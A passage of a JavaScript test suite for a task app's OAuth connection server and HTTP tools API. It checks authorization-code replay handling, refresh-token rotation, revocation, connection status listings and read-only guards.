    expect((await trade(s)).body.error).toBe("invalid_grant");

    const t = await signIn("oauth-code2@example.com");
    expect((await trade(t, { client_id: "zcl_other" })).body.error).toBe("invalid_grant");
    const u = await signIn("oauth-code3@example.com");
    expect((await trade(u, { redirect_uri: "https://claude.ai/other" })).body.error).toBe("invalid_grant");

    // Once the app has used what the code gave it, the code turning up
    // again is somebody else.
    const v = await signIn("oauth-code4@example.com");
    const first = await trade(v);
    expect(first.statusCode).toBe(200);
    expect((await mcpList(first.body.access_token)).statusCode).toBe(200);
    const replay = await trade(v);
    expect(replay.body.error).toBe("invalid_grant");
    expect((await mcpList(first.body.access_token)).statusCode).toBe(401);
  });

  it("a code whose answer never arrived can be traded again by the same app, and only by it", async () => {
    const s = await signIn("oauth-code-lost@example.com");
    const lost = await trade(s);
    expect(lost.statusCode).toBe(200);
    // The app never saw that answer, so it asks again.
    const again = await trade(s);
    expect(again.statusCode).toBe(200);
    expect(again.body.access_token).not.toBe(lost.body.access_token);
    // Only one set of tokens exists: the lost ones were cancelled.
    expect((await mcpList(lost.body.access_token)).statusCode).toBe(401);
    expect((await mcpList(again.body.access_token)).statusCode).toBe(200);
    expect((await session(s.person)("GET", "/ai/grants")).body.grants).toHaveLength(1);

    // Without the verifier, the same code is still a replay.
    const t = await signIn("oauth-code-lost2@example.com");
    const firstT = await trade(t);
    expect((await trade(t, { code_verifier: pkce().verifier })).body.error).toBe("invalid_grant");
    expect((await mcpList(firstT.body.access_token)).statusCode).toBe(401);
  });

  const refresh = (s, token) =>
    form("/api/oauth/token", { grant_type: "refresh_token", refresh_token: token, client_id: s.client.client_id });
  /** Make every exchange so far look as if it happened `minutes` ago. */
  const ageExchanges = (minutes) =>
    db.prepare(`UPDATE ai_tokens SET used_at = ? WHERE kind = 'refresh' AND used_at IS NOT NULL`).run(
      new Date(Date.now() - minutes * 60_000).toISOString()
    );

  it("refresh tokens rotate, and an old one turning up later is refused without ending the connection", async () => {
    const s = await signIn("oauth-refresh@example.com", { canWrite: true });
    const first = (await trade(s)).body;
    expect(first.scope).toBe("tasks.read tasks.write");
    const second = await refresh(s, first.refresh_token);
    expect(second.statusCode).toBe(200);
    expect(second.body.refresh_token).not.toBe(first.refresh_token);
    expect((await mcpList(second.body.access_token)).statusCode).toBe(200);

    ageExchanges(5);
    const stale = await refresh(s, first.refresh_token);
    expect(stale.body.error).toBe("invalid_grant");
    // It gave nothing out, and what the app is using carries on.
    expect((await mcpList(second.body.access_token)).statusCode).toBe(200);
    expect((await refresh(s, second.body.refresh_token)).statusCode).toBe(200);
    const grants = (await session(s.person)("GET", "/ai/grants")).body.grants;
    expect(grants).toEqual([expect.objectContaining({ label: "Claude", status: "active" })]);
  });

  it("a refused renewal and a change tried while read-only are listed under the connection, newest first", async () => {
    const s = await signIn("oauth-problems@example.com");
    const first = (await trade(s)).body;
    const second = (await refresh(s, first.refresh_token)).body;
    await invoke("/api/mcp", {
      method: "POST",
      headers: { Authorization: `Bearer ${second.access_token}`, "Content-Type": "application/json" },
      body: { jsonrpc: "2.0", id: 2, method: "tools/call", params: { name: "create_task", arguments: { title: "x" } } },
    });
    ageExchanges(5);
    await refresh(s, first.refresh_token);
    const [grant] = (await session(s.person)("GET", "/ai/grants")).body.grants;
    expect(grant.problems.map((p) => p.code)).toEqual(["refresh_refused", "read_only"]);
    expect(grant.problems[1].message).toContain("create_task");
  });

  it("refusals in a row with no use between them say the app needs reconnecting, until it works again", async () => {
    const s = await signIn("oauth-refused@example.com");
    const first = (await trade(s)).body;
    const second = (await refresh(s, first.refresh_token)).body;
    expect((await mcpList(second.access_token)).statusCode).toBe(200);
    ageExchanges(5);
    const status = async () => (await session(s.person)("GET", "/ai/grants")).body.grants[0].status;

    await refresh(s, first.refresh_token);
    expect(await status()).toBe("active");
    await refresh(s, first.refresh_token);
    expect(await status()).toBe("needs_reconnect");
    // Using the connection shows it was fine all along.
    expect((await mcpList(second.access_token)).statusCode).toBe(200);
    expect(await status()).toBe("active");
  });

  it("an app whose refresh answer never arrived can ask again, however much later, and stays connected", async () => {
    const s = await signIn("oauth-refresh-lost@example.com");
    const first = (await trade(s)).body;
    expect((await mcpList(first.access_token)).statusCode).toBe(200);
    // The answer to this one is lost on the way back.
    const lost = await refresh(s, first.refresh_token);
    expect(lost.statusCode).toBe(200);

    ageExchanges(6 * 60);
    purgeExpiredAiRecords(db);
    const again = await refresh(s, first.refresh_token);
    expect(again.statusCode).toBe(200);
    expect((await mcpList(again.body.access_token)).statusCode).toBe(200);
    // What was lost is cancelled, so it's no use to anyone who finds it.
    expect((await mcpList(lost.body.access_token)).statusCode).toBe(401);
    expect((await refresh(s, lost.body.refresh_token)).body.error).toBe("invalid_grant");
    expect((await session(s.person)("GET", "/ai/grants")).body.grants).toHaveLength(1);

    // From here on the app has its tokens, so the old one is finished.
    ageExchanges(5);
    expect((await refresh(s, first.refresh_token)).body.error).toBe("invalid_grant");
    expect((await mcpList(again.body.access_token)).statusCode).toBe(200);
  });

  it("two requests refreshing at the same moment both get tokens that work", async () => {
    const s = await signIn("oauth-refresh-twice@example.com");
    const first = (await trade(s)).body;
    const one = await refresh(s, first.refresh_token);
    expect((await mcpList(one.body.access_token)).statusCode).toBe(200);
    const two = await refresh(s, first.refresh_token);
    expect(two.statusCode).toBe(200);
    expect((await mcpList(one.body.access_token)).statusCode).toBe(200);
    expect((await mcpList(two.body.access_token)).statusCode).toBe(200);
    // Each line carries on by itself.
    expect((await refresh(s, one.body.refresh_token)).statusCode).toBe(200);
    expect((await refresh(s, two.body.refresh_token)).statusCode).toBe(200);
  });

  it("keeps an exchanged refresh token for a day once its answer is known to have arrived, and longer when it isn't", async () => {
    const s = await signIn("oauth-refresh-purge@example.com");
    const first = (await trade(s)).body;
    const second = (await refresh(s, first.refresh_token)).body;
    const firstHash = createHash("sha256").update(first.refresh_token).digest("hex");
    const count = () => Number(db.prepare(`SELECT COUNT(*) AS n FROM ai_tokens WHERE token_hash = ?`).get(firstHash).n);
    ageExchanges(25 * 60);
    purgeExpiredAiRecords(db);
    expect(count()).toBe(1);
    await mcpList(second.access_token);
    purgeExpiredAiRecords(db);
    expect(count()).toBe(0);
  });

  it("signing the same app in again updates its one connection", async () => {
    const s = await signIn("oauth-again@example.com");
    await trade(s);
    const { verifier, challenge } = pkce();
    const started = await authorize({ response_type: "code", client_id: s.client.client_id, redirect_uri: CALLBACK, code_challenge: challenge, code_challenge_method: "S256" });
    const requestId = String(started.headers.Location).split("/connect/")[1];
    const decided = await session(s.person)("POST", `/ai/connect/${requestId}`, { approve: true, can_write: true });
    const code = new URL(decided.body.redirect_to).searchParams.get("code");
    expect((await form("/api/oauth/token", { grant_type: "authorization_code", code, code_verifier: verifier, client_id: s.client.client_id })).statusCode).toBe(200);
    const grants = (await session(s.person)("GET", "/ai/grants")).body.grants;
    expect(grants).toHaveLength(1);
    expect(grants[0].can_write).toBe(true);
  });

  it("revoking a token disconnects the app, and unknown tokens are accepted quietly", async () => {
    const s = await signIn("oauth-revoke@example.com");
    const tokens = (await trade(s)).body;
    expect((await form("/api/oauth/revoke", { token: tokens.access_token })).statusCode).toBe(200);
    expect((await mcpList(tokens.access_token)).statusCode).toBe(401);
    expect((await form("/api/oauth/token", { grant_type: "refresh_token", refresh_token: tokens.refresh_token, client_id: s.client.client_id })).body.error).toBe("invalid_grant");
    expect((await form("/api/oauth/revoke", { token: "zeph_at_unknown" })).statusCode).toBe(200);

    // Settings says it ended and why, until the person clears the notice.
    const api = session(s.person);
    const [ended] = (await api("GET", "/ai/grants")).body.grants;
    expect(ended).toMatchObject({ label: "Claude", status: "ended", ended_reason: "app" });
    expect((await api("DELETE", `/ai/grants/${ended.id}`)).statusCode).toBe(200);
    expect((await api("GET", "/ai/grants")).body.grants).toEqual([]);
  });

  it("a replayed code's ended connection is listed with its reason; one the person disconnects isn't", async () => {
    const s = await signIn("oauth-ended-reasons@example.com");
    const first = await trade(s);
    await mcpList(first.body.access_token);
    await trade(s);
    expect((await session(s.person)("GET", "/ai/grants")).body.grants).toEqual([
      expect.objectContaining({ status: "ended", ended_reason: "code_replay" }),
    ]);

    const t = await signIn("oauth-ended-user@example.com");
    await trade(t);
    const api = session(t.person);
    const [grant] = (await api("GET", "/ai/grants")).body.grants;
    await api("DELETE", `/ai/grants/${grant.id}`);
    expect((await api("GET", "/ai/grants")).body.grants).toEqual([]);
  });

  it("connecting the same app again after it registered afresh replaces its connection, keeping changes allowed if they were", async () => {
    const s = await signIn("oauth-reregister@example.com", { canWrite: true });
    const oldTokens = (await trade(s)).body;
    expect((await mcpList(oldTokens.access_token)).statusCode).toBe(200);
    const api = session(s.person);
    const [before] = (await api("GET", "/ai/grants")).body.grants;
    expect(before.redirect_host).toBe("claude.ai");

    // claude.ai registers again, as it does each time it's reconnected.
    const client = (await register({ client_name: "Claude", redirect_uris: [CALLBACK] })).body;
    const { verifier, challenge } = pkce();
    const started = await authorize({ response_type: "code", client_id: client.client_id, redirect_uri: CALLBACK, code_challenge: challenge, code_challenge_method: "S256", scope: "tasks.read tasks.write" });
    const requestId = String(started.headers.Location).split("/connect/")[1];
    // The consent page knows it's a reconnect, and what was allowed.
    const asked = (await api("GET", `/ai/connect/${requestId}`)).body;
    expect(asked.existing).toEqual({ label: "Claude", can_write: true, created_date: before.created_date });
    const decided = await api("POST", `/ai/connect/${requestId}`, { approve: true, can_write: true });
    const code = new URL(decided.body.redirect_to).searchParams.get("code");
    const fresh = await form("/api/oauth/token", { grant_type: "authorization_code", code, code_verifier: verifier, client_id: client.client_id });
    expect(fresh.statusCode).toBe(200);

    const grants = (await api("GET", "/ai/grants")).body.grants;
    expect(grants).toHaveLength(1);
    expect(grants[0]).toMatchObject({ id: before.id, can_write: true, status: "active" });
    // Only the app just approved gets in.
    expect((await mcpList(fresh.body.access_token)).statusCode).toBe(200);
    expect((await mcpList(oldTokens.access_token)).statusCode).toBe(401);
    // The connection follows its new registration from here on.
    expect((await refresh({ client }, fresh.body.refresh_token)).statusCode).toBe(200);
  });

  it("a different app, or the same name returning somewhere else, gets a connection of its own", async () => {
    const s = await signIn("oauth-two-apps@example.com");
    await trade(s);
    const api = session(s.person);
    for (const [name, uri] of [["ChatGPT", "https://chatgpt.com/connector_platform_oauth_redirect"], ["Claude", "http://127.0.0.1:33418/callback"]]) {
      const client = (await register({ client_name: name, redirect_uris: [uri] })).body;
      const { challenge } = pkce();
      const started = await authorize({ response_type: "code", client_id: client.client_id, redirect_uri: uri, code_challenge: challenge, code_challenge_method: "S256" });
      const requestId = String(started.headers.Location).split("/connect/")[1];
      expect((await api("GET", `/ai/connect/${requestId}`)).body.existing).toBeNull();
      await api("POST", `/ai/connect/${requestId}`, { approve: true, can_write: false });
    }
    const hosts = (await api("GET", "/ai/grants")).body.grants.map((g) => `${g.label}@${g.redirect_host}`).sort();
    expect(hosts).toEqual(["ChatGPT@chatgpt.com", "Claude@127.0.0.1", "Claude@claude.ai"]);
  });
});

describe("the same tools over plain HTTP (/api/v1)", () => {
  const today = () => new Intl.DateTimeFormat("en-CA", { timeZone: "America/New_York" }).format(new Date());
  const sessionApi = (token) => async (method, path, body) =>
    invoke(`/api/apps/test-app${path}`, { method, headers: { Authorization: `Bearer ${token}`, "Content-Type": "application/json" }, body });
  const makeToken = async (session, canWrite) =>
    (await sessionApi(session)("POST", "/ai/tokens", { label: "Shortcuts", can_write: canWrite, time_zone: "America/New_York" })).body.token;
  const tool = (token, name, args, headers = {}) =>
    invoke(`/api/v1/tools/${name}`, { method: "POST", headers: { Authorization: `Bearer ${token}`, "Content-Type": "application/json", ...headers }, body: args });

  beforeEach(() => resetRateLimits());

  it("describes itself in OpenAPI, generated from the tools", async () => {
    const doc = await invoke("/api/v1/openapi.json");
    expect(doc.statusCode).toBe(200);
    expect(doc.body.openapi).toBe("3.1.0");
    expect(doc.body.servers).toEqual([{ url: "http://127.0.0.1:4173" }]);
    expect(doc.body.paths["/api/v1/tools/get_agenda"].post).toMatchObject({ operationId: "get_agenda", security: [{ bearer: [] }] });
    expect(doc.body.paths["/api/v1/tools/create_task"].post.requestBody.content["application/json"].schema.required).toEqual(["title"]);
    expect(Object.keys(doc.body.paths)).toHaveLength(allTools().length);
  });

  it("answers with readable text and data, and refuses with ok: false and the reason", async () => {
    const session = await login("v1-user@example.com");
    await sessionApi(session)("POST", "/entities/Task", { title: "Water the ferns", due_date: today() });
    const reader = await makeToken(session, false);

    const listed = await invoke("/api/v1/tools", { headers: { Authorization: `Bearer ${reader}` } });
    expect(listed.body.tools.map((t) => t.name)).not.toContain("create_task");

    const agenda = await tool(reader, "get_agenda", {});
    expect(agenda.statusCode).toBe(200);
    expect(agenda.body.ok).toBe(true);
    expect(agenda.body.text).toContain("Water the ferns");
    expect(agenda.body.data.days[0].tasks[0].title).toBe("Water the ferns");
    // An empty body is no arguments.
    expect((await invoke("/api/v1/tools/get_agenda", { method: "POST", headers: { Authorization: `Bearer ${reader}` } })).body.ok).toBe(true);

    const refused = await tool(reader, "create_task", { title: "From Siri", due_date: today() });
    expect(refused.statusCode).toBe(200);
    expect(refused.body.ok).toBe(false);
    expect(refused.body.text).toContain("can only read");
    expect((await tool(reader, "no_such_tool", {})).statusCode).toBe(404);
    expect((await tool(reader, "get_agenda", { days: "lots" })).body).toEqual({
      ok: false,
      text: '"days" must be a whole number.',
      spoken: '"days" must be a whole number.',
    });
    // What Siri reads: a sentence, no ids.
    expect(agenda.body.spoken).toBe("Today you have one thing: Water the ferns.");

    const writer = await makeToken(session, true);
    const added = await tool(writer, "create_task", { title: "From Siri", due_date: today() });
    expect(added.body.ok).toBe(true);
    expect(added.body.spoken).toBe("Added From Siri for today.");
    expect((await sessionApi(session)("GET", `/entities/Task/${added.body.data.id}`)).body.title).toBe("From Siri");
  });

  it("holds to the same guards as MCP", async () => {
    const session = await login("v1-guards@example.com");
    const token = await makeToken(session, false);
    expect((await tool("", "get_agenda", {})).statusCode).toBe(401);
    expect((await tool(session, "get_agenda", {})).statusCode).toBe(401);
    expect((await tool(token, "get_agenda", {}, { Origin: "https://evil.example" })).statusCode).toBe(403);
    const badJson = await invoke("/api/v1/tools/get_agenda", { method: "POST", headers: { Authorization: `Bearer ${token}`, "Content-Type": "application/json" }, body: "{nope" });
    expect(badJson.statusCode).toBe(400);
    expect((await invoke("/api/v1/tools/get_agenda", { headers: { Authorization: `Bearer ${token}` } })).statusCode).toBe(404);
  });
});

async function writeZip(entries) {
  const { planZip } = await import("./zip.js");
  const zip = planZip(entries);
  const chunks = [];
  await zip.write(async (chunk) => {
    chunks.push(chunk);
  });
  return Buffer.concat(chunks);
}
